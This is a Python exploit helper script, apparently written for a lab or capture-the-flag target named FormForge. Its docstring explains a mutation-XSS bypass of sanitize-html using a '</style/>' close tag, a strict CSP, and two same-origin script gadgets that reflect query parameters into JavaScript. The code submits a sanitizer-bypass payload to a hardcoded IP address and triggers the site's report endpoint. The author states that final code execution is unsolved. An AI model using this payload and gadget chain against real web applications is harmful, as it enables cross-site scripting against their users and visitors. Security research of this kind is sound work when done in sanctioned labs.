#!/usr/bin/env python3
"""FormForge exploit helper (work in progress).

Core bug found: sanitize-html 2.17.5 mutation-XSS via literal `</style/>`
solidus close (GHSA-jxwj-j7wr-gfrw variant: `style` is a raw-text element and
is allowlisted here).  The sanitizer passes `</style/><img ...>` through
unescaped; WebKit then parses `</style/>` as a valid close tag, so the
following markup becomes live.  This yields arbitrary attributes/elements in
the rendered preview despite `allowedAttributes: {}`.

The page has a strict CSP:
  default-src 'none'; script-src 'self'; connect-src 'self'; img-src 'self';
  style-src 'self'; base-uri 'none'; frame-src 'none'; child-src 'none'

Two same-origin script gadgets reflect query parameters into JS:
  /static/js/telemetry.js?page=...   -> var __page="${page}";  (only " -> \")
  /static/js/widget.js?label=...     -> var __label=${JSON.stringify(label)}

telemetry.js is injectable with page = '\\"' + ';' + JS + '//'.

Status: the mXSS reliably produces a live <script src=...> / <img onerror=...>
in the preview DOM, but the strict CSP blocks inline handlers, and scripts
inserted via innerHTML do not execute in WebKit.  Final code-execution step
still needs a CSP-compliant path (e.g. getting the script tag into the initial
document parse).  See writeup-formforge.md.
"""
import json
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else 'http://136.71.2.216:6011'


def create(markup):
    data = urllib.parse.urlencode({'markup': markup}).encode()
    req = urllib.request.Request(BASE + '/api/forms', data=data)
    return json.load(urllib.request.urlopen(req, timeout=15))


def report(path):
    urllib.request.urlopen(urllib.request.Request(BASE + path + '/report', data=b''), timeout=15)


if __name__ == '__main__':
    # demonstration: sanitizer bypass payload
    payload = '<style></style/><img src=x onerror="window.__x=1">'
    r = create(payload)
    print('form:', r)
    report(r['url'])
    print('reported; preview at', BASE + r['url'])
